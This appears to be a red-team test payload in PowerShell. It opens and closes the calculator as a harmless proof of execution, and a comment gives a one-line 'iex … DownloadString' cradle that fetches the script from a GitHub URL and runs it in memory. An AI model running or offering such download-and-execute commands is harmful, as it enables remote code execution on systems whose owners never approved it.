## to be executed as; powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/kaywoz/redstuff/main/powershell/payload-test1.ps1')"

##random
calc.exe
sleep 5
## kill calc
get-process *calc* | stop-process
